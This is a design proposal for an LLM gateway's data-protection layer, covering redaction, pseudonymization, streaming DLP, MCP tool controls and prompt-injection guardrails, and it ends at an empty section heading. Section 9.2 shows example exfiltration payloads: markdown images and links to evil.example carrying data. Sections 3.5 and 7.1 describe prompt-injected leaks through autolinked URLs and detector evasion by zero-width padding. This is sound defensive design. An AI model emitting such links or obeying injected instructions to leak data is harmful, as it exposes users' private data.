# Design: local data protection in the gateway (redaction, pseudonymization, DLP)

Status: design proposal (P0a). Not reviewed. No code exists for anything in
this document. Date: 2026-12-08. Revised 2026-12-09 to answer findings of the
W1 AI-assisted pre-review ([w1-ai-prereview.md](../review/w1-ai-prereview.md)):
PR-crypto-design-4 (section 3.5), -5 (section 7.1), -6 (sections 10.3 and
10.4) and PR-arch-3 (section 7.3). Each revision is a proposal pending P0a.
For the cryptographic items the text records the concern and a proposed
direction for the human cryptographic reviewer; it decides nothing.

Related designs in the same round: the privacy architecture
([privacy-architecture.md](privacy-architecture.md), which fixes the request
lifecycle, wire compatibility, fail-closed semantics and the confused-deputy
rule at a high level) and the data-in-use policy
([data-policy.md](data-policy.md), which defines classes, categories,
transforms, `rehydrate_to`, taint and velocity limits). This document goes
one level deeper on the transforms and the content inspection that the
gateway applies locally, before data leaves the organisation and before
model output reaches a sink.

## 1. Scope, goals and limits

In scope:

- one-way redaction and reversible, session-scoped pseudonymization;
- streaming rehydration of surrogates in model output;
- content detectors (secrets, PII, financial identifiers, code secrets) and
  how their precision and recall are measured;
- bounded inspection of attachments (PDF, CSV, archives, images);
- streaming DLP on server-sent events (SSE);
- MCP and tool-call inspection, tool allow-lists and tool secret brokering;
- prompt-injection and indirect-exfiltration guardrails;
- RAG and vector-store controls.

Out of scope here: classes and policy syntax (data-policy.md), identity and
egress (privacy-architecture.md), custody and envelope encryption
([vault-and-ledger.md](vault-and-ledger.md) part 1), the audit ledger format
([vault-and-ledger.md](vault-and-ledger.md) part 2), persistent cross-session
tokenization (vault, W2), differential privacy and synthetic evaluation
sandboxes (later research).

What this design cannot do, stated up front:

| Limit | Consequence |
|---|---|
| Detectors are probabilistic | A detector miss never allows anything. Fail-closed decisions rest on provenance labels and taint (data-policy.md section 4.3). Content detection is a second line |
| Pseudonymization is not anonymization | Context around a surrogate ("the CFO of our Lisbon subsidiary") can identify the person. Surrogates leak equality and frequency within a session |
| The gateway sees plaintext | Local transforms protect against the provider, not against a compromised gateway. The gateway is a high-value target and is hardened as such |
| Model output is attacker-influenced | Any value the gateway puts back into output can be steered by injected instructions. Rehydration is a confused-deputy risk (section 3) |
| Guardrails narrow channels, they do not close them | A model can leak data in plain prose to an authorised reader, by paraphrase, or through hosts on the allow-list. Section 9 lists what is not covered |

## 2. Transforms

The policy decides which transform applies to which class and category
(data-policy.md, `transform`). The gateway implements four kinds:

| Transform | Reversible | Where the mapping lives | Wave |
|---|---|---|---|
| `drop-field` | No | Nowhere | W1 |
| `redact` | No | Nowhere | W1 (default transform) |
| `pseudonymize` | Within one session only | Gateway memory, one session table | W1 late or W2, after G-SEC review |
| `tokenize` | Across sessions | Vault, keyed and persistent | W2, vault design, G-CRYPTO |

### 2.1 One-way redaction

Redaction replaces a detected span with a typed placeholder such as
`[REDACTED:EMAIL]`. Rules:

- The placeholder carries the entity type only. It MUST NOT carry an index
  (`EMAIL_1`, `EMAIL_2`), because an index leaks equality.
- It MUST NOT carry a hash, truncation or "last four digits" of the value. An
  unkeyed hash of a low-entropy value (a phone number, a card number, a name
  from a list) is reversible by dictionary. Showing the last four digits of a
  card number is a policy option only where the org asks for it, and it is
  recorded as a weaker transform.
- Nothing is kept. There is no table, so nothing can be rehydrated.

Redaction is the default because it has no state, no rehydration path and no
confused-deputy risk. The cost is quality: the model loses the ability to
refer to "the same person" across a conversation.

### 2.2 Reversible session-scoped pseudonymization

Pseudonymization replaces each distinct detected value with a surrogate,
keeps the mapping in a session table in gateway memory, and replaces
surrogates in the model's output with the original values when the output
goes to a cleared sink (section 3). Within a session the same value always
gets the same surrogate, so the model can reason about "the same customer".

Surrogates are random strings drawn from a local session table. They are not
computed from the value. The design does not use format-preserving encryption
(FF1, FF3-1) or any keyed function of the value. Such a construction would
make surrogates stable across sessions and would need cryptographic review.
If FPE or any deterministic keyed surrogate is ever proposed, it is
**G-CRYPTO (proposal, not approved)**.

The generation of random surrogates (randomness source, length, collision
handling) is itself listed as **G-CRYPTO (proposal, not approved)** in
privacy-architecture.md section 16, and this design keeps that gate.

#### 2.2.1 Surrogate formats

Two styles exist. The default is the tagged style.

**Tagged surrogates (default).** A surrogate is a delimited token with a
type and a random identifier, for example `⟦EMAIL·k7f3q2m9⟧`:

- an opening and closing delimiter chosen to be rare in real text (exact
  characters to choose by testing against models; plain ASCII
  `[[EMAIL_k7f3q2m9]]` is the fallback);
- the entity type, so the model knows what kind of value it is;
- a random identifier with a per-session random prefix, so surrogates from
  two sessions never match each other.

Security property (part of the G-CRYPTO item below): surrogates are sent to
the provider, so they are **not secrets** and the design never relies on
them being unguessable. The property that matters is a negligible chance of
accidental collision with model output or user text. Identifiers are drawn
from the operating system's CSPRNG (`getrandom`) with at least 64 random bits
per identifier (the 8-character example above has only about 41 bits and is
illustrative). The confused-deputy protection rests on the session,
principal and sink rules of section 3.1, never on the identifier.

Tagged surrogates cannot be mistaken for real values. They do not pass
validation in other systems (an email field, a payment API). They make
rehydration matching exact and cheap. The cost: some prompts need the value's
shape (for example "format this as a phone number"), and some models rewrite
unfamiliar tokens.

**Format-shaped surrogates (opt-in per entity type).** Where the model needs
the shape, the surrogate looks like the type but comes from a range that
cannot belong to a real entity:

| Entity type | Format-shaped surrogate source | Notes |
|---|---|---|
| Email address | Random local part at a `.invalid` domain (RFC 2606 reserves the `.test`, `.example`, `.invalid` and `.localhost` TLDs and the names `example.com`, `example.net` and `example.org`; only `.invalid` is used) | Cannot be delivered |
| IPv4 / IPv6 address | Documentation ranges (RFC 5737: `192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`; RFC 3849: `2001:db8::/32`) | Only 768 IPv4 values per session before reuse; fall back to tagged |
| Phone number | Ranges reserved for fiction where a country has them (for example the North American `555-01xx` block, reference to confirm per country) | Small ranges; fall back to tagged when exhausted |
| Payment card number | Random digits with a deliberately wrong Luhn check digit and an issuer prefix not used by real cards (prefix choice to confirm) | MUST fail Luhn, so it fails standard validation. A model may "correct" the check digit, which causes a silent rehydration miss; fidelity fixtures count this (section 5.3) |
| IBAN | Correct country and length, deliberately wrong ISO 7064 mod-97 check digits | MUST fail the check |
| Person name, address, free-text identifiers | Tagged only | Synthetic names collide with real people |
| Secrets and credentials | Never pseudonymized | Always redacted or denied (`aegisq.credential-egress`) |

Format-shaped surrogates have two known risks, which is why they are opt-in:
they can collide with a real value elsewhere in the conversation, and a
downstream system with weak validation can accept them. The table chooses
reserved or check-digit-failing ranges to reduce both, not to remove them.
Documentation ranges such as `192.0.2.0/24` and `555-01xx` also appear in
real documentation, tests and configuration, so a real value equal to a
live format-shaped surrogate can arrive later in the session.

**Format-shaped surrogates are never rehydrated in the MVP (normative;
threat rows P34, G17).** Only tagged surrogates are rehydrated. A
format-shaped surrogate stays in the output as is. If rehydration of
format-shaped surrogates is ever enabled, every later input and output of
the session MUST be checked against the live format-shaped surrogates, and a
surrogate that also occurs as real text is retired (no longer rehydrated)
from that point.

#### 2.2.2 Collisions

A surrogate MUST NOT equal any string that occurs in the session's inputs,
and MUST NOT equal another live surrogate. On generation, the gateway checks
the candidate against the session table and against the current request text
and redraws on a match. A real value equal to a live surrogate can also
arrive in a later turn. Each later turn therefore checks its inputs against
the live surrogates. On a match, the input string is treated as user data:
the gateway re-mints that surrogate (and stops rehydrating the old one) or
disables rehydration for it. A model may later produce a string equal to a
tagged surrogate on its own; with at least 64 random bits this is
negligible.

#### 2.2.3 Equality and frequency leakage

Consistent surrogates are needed for coherent answers. They also tell the
provider that two mentions refer to the same value and how often each value
occurs. Within one session this is accepted. Across sessions there is no
linkage, because each session draws fresh random surrogates. Options the
policy can choose per category:

| Option | Equality within session | Coherence |
|---|---|---|
| Consistent per session (default) | Leaked | Good |
| Fresh surrogate per occurrence | Hidden | Poor: the model cannot tell mentions apart or together |
| Redact | Hidden | None |

Because of this leakage, and because context identifies people,
pseudonymization alone SHOULD NOT declassify `restricted` data
(data-policy.md section 5.3 makes the same recommendation).

#### 2.2.4 Session table: lifetime and storage

| Property | Rule |
|---|---|
| Location | Process memory of one gateway replica. Never written to disk, the audit log, metrics, traces or crash reports |
| Key | (session ID, principal). The session ID is minted by the gateway and bound to the authenticated principal: at least 128 bits from the CSPRNG, opaque, always checked against the authenticated principal, never sufficient on its own to authorise anything, and never logged in clear. A client-supplied session ID is accepted only if it is already bound to the same principal |
| Contents | Original value, its class and categories, the surrogate, the minting request's ID |
| Bounds | Maximum entries and bytes per session and per replica (starting values to measure: 10,000 entries and 4 MiB per session). On reaching a bound, further values are redacted, not pseudonymized, or the request is denied in fail-closed scopes. `max_distinct_entities` in data-policy.md section 9 is enforced from the same count |
| Lifetime | An idle timeout and an absolute maximum (starting values: 30 minutes idle, 24 hours absolute), and explicit end of session. On expiry the table is dropped |
| Erasure | Values are overwritten on drop (best effort; it does not reach copies made by the allocator, the kernel or swap). Deployments SHOULD disable core dumps and swap for gateway processes |
| Replication | None. Rehydration needs session affinity. Replica loss or restart loses the table, so surrogates stay as surrogates in later output. That failure is safe for confidentiality and visible to users |

A per-replica table is a deliberate choice. A shared table (a cache cluster)
would put every live original value of every session in one more system.
That is deferred and would need its own design and review.

## 3. Rehydration

### 3.1 The confused-deputy rule

Model output is attacker-influenced. A retrieved document or tool result can
instruct the model to print a surrogate somewhere useful to an attacker: in a
URL, in a tool call, or in text sent to a different user. Rehydration MUST
happen only when all of the following hold:

1. **Same session, same principal.** The surrogate was minted in this
   session for this principal. A surrogate string from another session, from
   another principal, or that the gateway never minted is plain text.
2. **Cleared sink.** The sink that receives the rehydrated value is listed in
   the rule's `rehydrate_to` and is cleared for the original value's class
   and categories. The default sink list is "the calling principal's response
   body". Tool arguments, logs and other principals are not cleared unless a
   rule says so. **Agent principals (normative; threat rows P33, G16):** when
   the calling principal is an agent that runs tools itself, outside the
   gateway, its response body is not a controlled sink, because rehydrated
   values flow on into tools the gateway never sees. `rehydrate_to =
   principal` is therefore allowed for an agent principal only when that
   agent's tool calls are routed through the gateway's MCP proxy. Otherwise
   the agent's response is treated as an egress sink with its own clearance,
   set in policy (default: `internal`). Human-facing applications are not
   affected.
3. **Not inside a URL.** A surrogate inside a URL, a markdown link or image
   target, an HTML attribute, or a query parameter is never rehydrated,
   whatever the sink. This removes the simplest exfiltration path (section 9).
4. **Exact match.** The output contains the minted, tagged surrogate exactly.
   Format-shaped surrogates are not rehydrated in the MVP (section 2.2.1).

When any condition fails, the surrogate stays in the output and the audit
record counts it (count only, no value).

### 3.2 Model-mangled surrogates

Models change tokens: case (`EMAIL` to `Email`), spacing, dropped
delimiters, partial copies, translation of the type word, or merging two
surrogates. The MVP does exact matching only. A miss leaves a surrogate in
the output; it never puts the wrong value in.

Fuzzy matching (case-insensitive tags, tolerant delimiters, edit distance on
the identifier) would raise the hit rate and widen the confused-deputy
surface: an attacker who can make the model emit near-surrogates gets more
chances to trigger rehydration. Any fuzzy rule is a **G-SEC** decision and
needs measurement first (section 5.3 measures the mangle rate per model).

### 3.3 Streaming rehydration (SSE)

Providers stream output as SSE events. A surrogate can be split across
events (`⟦EMA` in one event, `IL·k7f3q2m9⟧` in the next). The gateway keeps
one buffer per text stream (per choice in OpenAI Chat Completions, per
content block in Anthropic Messages):

- The matcher is a multi-pattern automaton over the live surrogates of the
  session (Aho-Corasick style).
- After each event, the gateway releases all text that cannot be the start of
  a live surrogate, and holds back only the longest suffix that is a prefix
  of some live surrogate. With tagged surrogates this suffix is empty unless
  the text ends inside an opening delimiter, so the usual delay is zero.
- The hold-back is bounded by the longest live surrogate by construction. If
  the buffer would ever exceed that bound, that is a bug: the stream is
  treated as an internal error (deny in enforcing modes,
  privacy-architecture.md section 9).
- At end of stream, held text is flushed unchanged.

Tool-call arguments stream as partial JSON fragments. They are not
rehydrated or released piecemeal. The gateway buffers each tool call's
arguments whole (bounded, starting value 64 KiB), inspects them, and then
releases them (section 8).

### 3.4 Surrogates that reach tools and MCP servers

When the model proposes a tool call whose arguments contain surrogates:

| Tool's clearance | Gateway action |
|---|---|
| Cleared for the original class, and the rule's `rehydrate_to` lists this tool | Rehydrate in the arguments, then apply the tool's own checks (section 8) |
| Not cleared, but the tool works with opaque identifiers | Pass the surrogate unchanged. The tool sees a meaningless token |
| Not cleared, and a surrogate there is useless or harmful (for example an email-sending tool) | Deny the tool call |

Tool results come back into the model's context. If a result contains an
original value already in the session table, the gateway replaces it with
the existing surrogate, so the model sees one consistent token. New values
found in tool results are detected and pseudonymized or redacted under the
same rules as user input.

### 3.5 Order of processing on a response stream (normative, G-SEC)

If rehydration ran first, an original value could be restored inside a link
before the guardrails act. If the guardrails ran on text that had not been
parsed, the "never inside a URL" rule would have nothing to stand on (threat
rows P36, G18). Each response stream is processed in this fixed order:

1. Parse markup, links, image targets, HTML and URLs on the **surrogate
   form** of the text (as received from the provider).
2. Apply the exfiltration guardrails of section 9 to that parse.
3. Rehydrate only inside text spans that step 1 classified as plain text and
   that the sink is cleared for (section 3.1). Never inside URL, link, image
   or attribute spans. A surrogate is rehydrated only when the characters
   on both sides of it are URL-terminating boundaries in the grammar of
   the client that renders the text (start or end of the span, whitespace,
   or a character the client's autolinker stops at).
4. Parse the rehydrated text again, with the same parser and the client
   grammar of step 3, and undo the rehydration of any span that is no longer
   plain text in that parse (it goes back to the surrogate).
5. Run output DLP (section 7) on the result.
6. Release the text to the client, subject to the hold-back of section 3.3.

**Why steps 3 and 4 (proposal answering PR-crypto-design-4; threat row
P98).** Step 1 parses once, on the surrogate form. A client autolinker, for
example a GitHub Flavored Markdown one, does not stop at the surrogate
delimiters `⟦` or `[`, so in `https://allowed.example/track?u=⟦EMAIL·…⟧` the
parser of step 1 can end the URL before the surrogate and call the surrogate
plain text, while the client extends the URL over the restored value and
renders a link that carries an e-mail address to `allowed.example`. Section
9.2 now also lists bare URLs. Which client grammars the gateway models (GFM,
CommonMark, chat clients' own markup) and what it does for a client whose
grammar it does not know (proposed: treat every surrogate adjacent to
non-whitespace as inside a URL, so it is not rehydrated) are open questions
for the P0a security reviewer. This is a parsing rule (G-SEC), not a
cryptographic one.

Tool-call arguments follow the same order after they are buffered whole.
privacy-architecture.md section 4.3 refers to this section.

## 4. Detectors

### 4.1 Detector families

All detectors run locally. In W1 they are deterministic: patterns,
checksums and context words. ML classifiers (named-entity recognition for
names and addresses) are W2 and are bounded by a per-scope timeout; a timeout
means "unknown class" (privacy-architecture.md section 4.1).

| Family | Examples | Technique | Precision aids |
|---|---|---|---|
| Secrets | Provider API keys with documented prefixes, cloud access key IDs, private key PEM and OpenSSH headers, JWTs, bearer tokens in headers, connection strings with passwords, webhook URLs with embedded tokens | Prefix patterns per provider; structure checks | Prefix plus length plus charset; checksum where a provider defines one (to confirm per provider) |
| Code secrets | `.env` contents, `password = "..."` assignments in pasted code, cloud credential files, `Authorization:` headers in pasted curl commands | Assignment patterns, file-shape recognition, entropy on the value with a keyword nearby | Entropy alone is a weak signal and is never sufficient on its own for a deny-only decision; it raises the category |
| PII | Email, phone, IP address, national identifiers per country, dates of birth near context words | Patterns per country; checksum where the identifier has one | Country list per org; context words |
| Financial | Payment card numbers, IBAN, BIC/SWIFT codes, US ABA routing numbers | Patterns plus Luhn (cards), ISO 7064 mod-97 (IBAN), the ABA checksum | Checksums remove most false positives on digit runs |
| Names and addresses | Person names, postal addresses | ML (W2) | Low precision on short text; never a sole basis for allowing anything |

Rules that apply to every detector:

- **Values are never recorded.** A finding is the detector name, the entity
  type, the location (message index, JSON path, character offsets) and a
  count. The same rule as T1 for private keys ([THREAT_MODEL.md](../THREAT_MODEL.md)).
  The value exists only in request memory and, for pseudonymization, in the
  session table.
- **Secrets are never transformed into something reversible.** They are
  denied by the built-in `aegisq.credential-egress` rule or redacted.
- **Normalisation before matching.** Text is normalised (Unicode NFKC,
  zero-width characters removed, common homoglyphs folded, whitespace inside
  digit runs collapsed) with an offset map back to the original, so a
  redaction removes the original span.
- **Linear-time matching.** Patterns run on an engine without backtracking
  (the Rust `regex` crate guarantees linear time), so a crafted prompt cannot
  cause catastrophic backtracking. Patterns are compiled once per policy
  bundle. This is a **G-SEC** item.
- **Encoded content.** W1 does not decode base64, hex or URL encoding inside
  prompts, except a bounded decode of base64 blocks that look like PEM bodies
  or `.env` files, for the secrets family only. Encoded data is a known miss
  (section 4.3).

### 4.2 Where detectors run

| Point | What is inspected | Primary purpose |
|---|---|---|
| Request to provider | Every text field of the parsed request: system prompt, messages, tool results the client sends back, tool definitions | Stop data leaving; raise class |
| Response from provider | Text output, proposed tool calls, citations and URLs | Stop secrets and exfiltration URLs reaching sinks; guardrails |
| MCP `tools/call` | Arguments | Stop data reaching a tool not cleared for it |
| MCP tool result, `resources/read` | Result content | Keep secrets out of the model context; raise taint |
| RAG ingestion (section 10) | Chunks before embedding | Label chunks; keep restricted text from external embedding APIs |

### 4.3 Honest limits

DLP helps against accidents. It does not stop a determined insider, who can
split, encode, translate or paraphrase data. It does not stop a model from
describing data it was given. This is why the policy design never lets a
detector miss allow a flow that provenance or taint would deny, and why
`restricted` scopes rely on labels and deny, not on redaction quality.

## 5. Precision and recall on a labelled corpus

Detector quality is measured, published as numbers, and protected by a
regression gate, as `tests/corpus` does for the scanner today: committed
labels, a pinned baseline of aggregate precision and recall per split, a
holdout split, and CI that fails when a number gets worse, never because it
is below an absolute threshold.

### 5.1 Corpus

A new DLP corpus (proposed location `tests/dlp-corpus/`, created only when
the gateway work starts, not in the frozen 1.0 tree):

- **Synthetic only.** No real personal data and no real secrets. Values come
  from generators: reserved ranges, documented test card numbers that pass
  Luhn, and fake keys with valid provider prefixes and a `TESTONLY` marker in
  the body where the format allows it.
- **Realistic carriers.** Chat transcripts, pasted code, stack traces, CSV
  extracts, emails, support tickets, in several languages, with values
  embedded in context.
- **Adversarial set.** Values split by spaces or newlines, zero-width
  characters, homoglyphs, base64 and URL encoding, values split across two
  messages, values split across SSE events.
- **Negative set.** Text full of near-misses: order numbers, UUIDs, git
  hashes, version strings, phone-like product codes, Luhn-valid numbers that
  are not cards.
- **Labels.** Per value: file, character span, entity type, family. Labels
  are reviewed by a human before the baseline is pinned (as for the scanner
  corpus, labels written by an agent are marked until spot-checked).

### 5.2 Metrics

| Metric | Definition |
|---|---|
| Span precision | Detected spans that overlap a labelled span of the same type, over all detected spans |
| Span recall | Labelled spans overlapped by a detection of the same type, over all labelled spans |
| Redaction leak rate | Labelled values whose characters survive redaction, in whole or in part (a partial overlap that leaves four digits of a card number counts as a leak) |
| Per-family and per-language breakdown | As above, by family and by carrier language |
| Adversarial recall | Recall on the adversarial set, reported separately so it is never averaged away |
| Latency | Detector time per KiB, p50 and p99, on a reference machine |

`BASELINE.json` for the DLP corpus holds aggregate numbers only, with the
SHA-256 of the corpus and labels it was computed from.

### 5.3 Rehydration fidelity

The mangle rate (section 3.2) depends on the model. It is measured offline
from recorded outputs of each supported model on synthetic prompts that
contain surrogates: exact-hit rate, miss rate by mangle kind (including
check digits a model "corrected"), and false rehydration rate. The false
rate is zero by construction only for exact matching of **tagged**
surrogates. It is not zero for format-shaped surrogates, because the same
value can occur as real text (section 2.2.1), which is why those are not
rehydrated in the MVP. Recorded
outputs become `aegisq policy test` fixtures, so the gate replays them in CI
without calling any provider.

## 6. Multimodal and attachment inspection

The MVP rejects non-text parts in enforcing modes (privacy-architecture.md
section 5). Later waves add bounded parsers. Every parser handles untrusted
input on a security boundary and is a **G-SEC** item with a fuzz target and
a threat-model row before code, as for JAR and OCI in the scanner.

### 6.1 Bounds

The scanner's `binary::Limits` (THREAT_MODEL.md T31: 512 MiB decompressed
per scan, 100,000 entries, 100:1 ratio, depth 3) are sized for offline
scans. The request path needs much tighter, per-request limits. Starting
values to measure:

| Limit | Gateway value (proposal) |
|---|---|
| Attachment size, compressed | 16 MiB |
| Decompressed bytes per request | 64 MiB |
| Entries per archive | 1,000 |
| Compression ratio per member | 100:1, checked while inflating |
| Archive nesting | 2 |
| Text extracted per attachment | 4 MiB |
| Parse time per attachment | 500 ms wall time |

Reaching a limit makes the part uninspectable (section 6.3), never a panic.
Archives are read in memory and never extracted. Encrypted members are not
decrypted and are uninspectable.

### 6.2 Formats

| Format | Approach | Wave |
|---|---|---|
| CSV, TSV | Streaming parse with row, column and cell-size caps. Column-level detection: sample each column, use header names as context, classify the column, then redact or pseudonymize whole columns | W2 |
| JSON, XML attachments | Typed or streaming parse with depth caps. XML entity expansion and external entities disabled | W2 |
| Office documents (zip plus XML) | Zip walker under the caps above, XML text only, no macros, no embedded objects followed | W2 |
| PDF | Text extraction in pure Rust: object count, stream count and decompression ratio capped, no JavaScript, no external references, no fonts beyond what text extraction needs. Image-only pages are uninspectable | W2 |
| Zip, tar, gzip | Same walker design as `binary/archive.rs` and `binary/oci.rs`, under the gateway caps | W2 |
| Images (screenshots, scans) | OCR (section 6.4) | W3 or optional |
| Audio, video | Not inspected | Deferred |

### 6.3 Uninspectable content

A part that cannot be parsed, exceeds a limit, is encrypted, or is of an
unknown type gets the class `max(session taint, scope default for
uninspectable content)`. In both enforcing modes (`transform` and
`fail-closed`) that default is `restricted`, so the part is denied unless the
destination is cleared for `restricted`. Otherwise an attacker could make
content deliberately uninspectable (an encrypted archive) to obtain a lower
class (threat rows P20, G7).

### 6.4 Panics, isolation and OCR

`catch_unwind` contains a panic in AegisQ's Rust code and turns it into
"uninspectable". It does not contain an abort, a stack overflow in a C
library, or memory corruption (PERFORMANCE.md documents this for the
scanner). Therefore:

- Pure-Rust parsers run in process, under the bounds and `catch_unwind`.
- Any parser with C or C++ code (OCR engines in practice) runs out of
  process, in a sandbox with no network, a memory limit, a CPU time limit and
  a syscall filter. A crash or timeout is "uninspectable".
- OCR recall on screenshots, photos and handwriting is low. OCR text is a
  second line like any detector: an image from a `restricted`-tainted session
  is governed by taint, not by what OCR found.

## 7. Streaming DLP on SSE

### 7.1 Sliding window

Detectors need context: a card number, a key with its prefix, a URL with
its query string. For each text stream the gateway keeps a window:

- On each event, the new text is appended to the held tail, detectors run
  over the tail plus the new text, and text that is now further back than
  the longest pattern (W, set per policy bundle; starting value 512
  characters, larger for URLs, section 9) is released to the client.
- **W counts normalised characters, not raw bytes (proposal answering
  PR-crypto-design-5; threat row P99).** Detectors match the normalised
  text of section 4.1, so the window is measured on it too, and the release
  point is mapped back to the raw stream through the offset map. Measured in
  raw bytes, a key with several zero-width characters after each of its
  characters fills the window before its tail arrives, its prefix is
  released, and the detector never sees the whole key.
- **Runs of characters that normalise away are capped.** A run of more than
  a set number of characters that normalisation removes (zero-width
  characters, joiners, variation selectors; starting value 16) inside a
  token is itself a detector hit (`aegisq.padding`): it raises the
  stream's suspicion and, in enforcing modes, halts the stream under 7.3
  in scopes tainted above `public`. The raw bytes held for one window are
  also bounded (starting value 8 times W in bytes); reaching that bound
  halts the stream under 7.3 in enforcing modes instead of releasing
  uninspected text. The cap values and the hit's outcome are open questions
  for the P0a security reviewer; the DLP corpus (section 5.1) gains padded
  cases (zero-width, joiner and variation-selector padding inside keys,
  card numbers and URLs) with the baseline gate.
- The release point never falls inside a detected span or an open markdown
  link or image construct.
- The rehydration hold-back (section 3.3) and the DLP window share one buffer;
  the larger requirement wins.

### 7.2 Latency budget

The design targets in privacy-architecture.md section 10 apply. For
streaming:

| Item | Target (to measure) |
|---|---|
| Processing time per SSE event | p99 under 2 ms for regex and checksum detectors |
| Added time to first visible token | No more than one window of text |
| Steady-state delay | The window: the client sees text about W normalised characters behind the provider |

Scopes choose one of two delivery modes:

| Mode | Behaviour | Use |
|---|---|---|
| `window` | Stream through the sliding window | Default for `public` and `internal` sessions |
| `buffer-full` | Collect the whole response, inspect, then send it (as a single response or replayed as SSE) | Scopes that cannot accept partial delivery; recommended for sessions tainted `restricted` |

### 7.3 Halting mid-stream

Text already released cannot be recalled. When inspection triggers a deny
mid-stream (a secret in output, an exfiltration URL in a `fail-closed`
scope, a parse error, a buffer bug):

1. The held window, which contains the offending span, is not released.
2. The gateway sends the protocol's error event where the API defines one
   (Anthropic Messages defines an `error` event; the OpenAI Chat Completions
   equivalent is to confirm per API version). Otherwise it closes the stream
   without the normal end marker (for OpenAI, `data: [DONE]`), so the client
   sees a truncated stream, not a normal finish.
3. The gateway cancels the upstream request, so the provider stops
   generating.
4. The audit record notes that a partial response was delivered, and the
   rule ID. It records no byte, character or token count of what was
   delivered: a length of a response, like any length of content, is not
   recorded (PR-arch-3; threat row P64).

What the client sees depends on its SDK: some raise an error, some return
the partial text as if complete (behaviour to confirm per SDK). This is why
`buffer-full` exists. Where a guardrail can neutralise rather than halt (for
example rewriting an image URL, section 9), it does so and the stream
continues.

## 8. MCP and tool-call interception

privacy-architecture.md section 4.2 gives the per-message table. This
section adds the data-protection rules.

### 8.1 Both directions are inspected

- **Arguments** (model to tool): buffered whole, parsed against the input
  schema **pinned at approval** (section 8.2), never the schema the server
  currently declares, which the server controls (unknown properties are
  rejected, as for provider APIs), run through the detectors, and checked against the tool's sink
  clearance and the session taint. Surrogates follow section 3.4.
- **Results** (tool to model): parsed, run through the detectors, secrets
  redacted before they enter the model context, new values pseudonymized or
  redacted, session taint raised by the tool's declared output class, and
  the result marked as a possible indirect prompt-injection source.

### 8.2 Tool allow-lists

A tool is identified by (MCP server identity, tool name). The policy lists,
per principal and project, which tools may be called, each with:

| Attribute | Meaning |
|---|---|
| `clearance` | Highest class its arguments may carry |
| `output_class` | Class its results raise the session taint to |
| `egress` | `none` (local computation), `fixed` (calls a known set of hosts), `open` (can reach any URL: web fetch, HTTP request, email, chat posting) |
| `rehydrate` | Whether surrogates may be rehydrated into its arguments |

Tools with `egress = open` are cleared for `public` by default. A web-fetch
tool in a session tainted `confidential` is denied unless a rule says
otherwise, because it is a general exfiltration channel. Provider-executed
tools (a provider's own web search or fetch, enabled by a request field) are
treated as `egress = open` tools and are denied by default
(privacy-architecture.md section 5).

**Tool-definition pinning (threat rows P43, P44, G19).** At approval, the
gateway pins a SHA-256 over a canonical serialisation of the whole tool
definition: name, description, `inputSchema` (including property
descriptions and titles) and annotations. An unkeyed hash is fine here: this
is the integrity of public data, not hiding. On `tools/list`, any change is
drift and removes the tool until it is re-approved, in every mode (injected
instructions can sit in any of those fields). The pinned schema is the one
used for argument checks. A tool name offered by two of a principal's
servers is refused (tool shadowing) until the policy names which server
provides it.

### 8.3 Secret brokering for tools

Tools need credentials (a CRM token, a database password). The rules match
credential brokering for providers (privacy-architecture.md section 7):

- No token passthrough: the client's inbound credential, and any token
  issued to the gateway for its own use, are never forwarded upstream to an
  MCP server. Each tool has its own credential, scoped to that tool, and
  selected by (tenant, destination, principal); per-user delegated tokens are
  used where the tool supports them (threat rows P45, P9). The MCP
  authorization specification's guidance on token passthrough is a reference
  to confirm.
- Credentials never appear in the model context, in tool definitions or in
  tool arguments. The model calls the tool by name; the gateway adds the
  credential when it forwards the call to an HTTP MCP server (header or
  transport auth), fetched from the vault or an external secret manager.
- A credential-shaped value in model-proposed arguments is denied by
  `aegisq.credential-egress`, whoever it is for.
- Tool results are scanned for secrets (a tool that echoes its own token, an
  error message with a connection string) and those are redacted before the
  model sees them.
- stdio MCP servers run as child processes of the host, outside the gateway.
  The gateway cannot broker their secrets or see their calls unless the host
  launches them through an AegisQ wrapper, which is deferred. AIBOM discovery
  reports them.

## 9. Prompt-injection and indirect-exfiltration guardrails

### 9.1 Approach

The design does not depend on detecting prompt injection. Injection
classifiers are unreliable against adaptive attackers. Instead it limits
what a model can do with data once its instructions are subverted, using
taint and sink clearance. An optional injection classifier can add a signal
(raise suspicion, move the session to a stricter mode), but it is never the
only basis for allowing anything.

### 9.2 Output channels and rules

| Channel | Example | Rule |
|---|---|---|
| Markdown image | `![x](https://evil.example/p?d=SECRET)` rendered by the client, which fetches the URL | Image targets are allowed only to hosts on the image allow-list. Others are rewritten to an inert placeholder in every enforcing mode |
| Markdown or HTML link | `[click](https://evil.example/?q=...)` | Links to hosts off the link allow-list keep their text and lose the URL, or the URL is shown as inert text, per scope |
| Query parameters and fragments | Data in `?q=` or `#...` on an allowed host | When the session is tainted above `public`, query strings and fragments on links and images are stripped unless the exact host and path are listed with parameters allowed |
| Hostnames | `secret-in-subdomain.evil.example` | Host allow-lists are exact hosts, never suffix patterns |
| HTML and data URIs | `<img src=...>`, `data:` URIs | Raw HTML image and script tags and `data:` URIs in output are neutralised |
| Tool calls | `http_get(url=...)`, `send_email(to=...)` | Section 8: clearance against taint, `egress = open` tools restricted |
| Surrogates in URLs | A surrogate inside a URL | Never rehydrated (section 3.1) |
| Bare URLs (autolinks) | `https://allowed.example/t?u=` followed directly by text the client's autolinker extends the URL over | Parsed as URLs with the client's autolink rules, so the rules for links, query strings and hosts above apply to them; a surrogate directly after one is not rehydrated (section 3.5 steps 3 and 4; PR-crypto-design-4) |
| Volume | Many small leaks | Velocity limits (data-policy.md section 9) |

Parsing markdown and URLs out of a stream is a **G-SEC** item. URLs are
held in the window until their closing delimiter, up to a cap (starting
value 2 KiB); a URL longer than the cap is treated as suspicious and
neutralised.

### 9.3 What this does not cover

- **Leaks to an authorised reader.** If the user who receives the answer is
  allowed to see the data, an injected instruction can still make the model
  show it in plain text. The gateway controls sinks, not the reader's next
  action.
- **Allowed hosts that store user content.** An allow-listed host with an
  open redirect, a public paste or issue feature, or an analytics endpoint
  can carry data. Allow-lists MUST be minimal; the design cannot vet hosts.
- **Paraphrase and steganography.** Data can be re-expressed in ways no
  detector recognises.
- **Clients and agents that bypass the gateway.** A client that renders
  images from another source, or an agent runtime that executes tools
  locally without routing through the gateway, is outside this control.
  Egress controls and AIBOM detection are the defence there
  (privacy-architecture.md section 8).
- **Injection that changes decisions, not data flow.** A subverted model can
  give wrong answers or take allowed actions with harmful effect. That is an
  application-safety problem, not a data-protection one.

## 10. RAG and vector-store controls

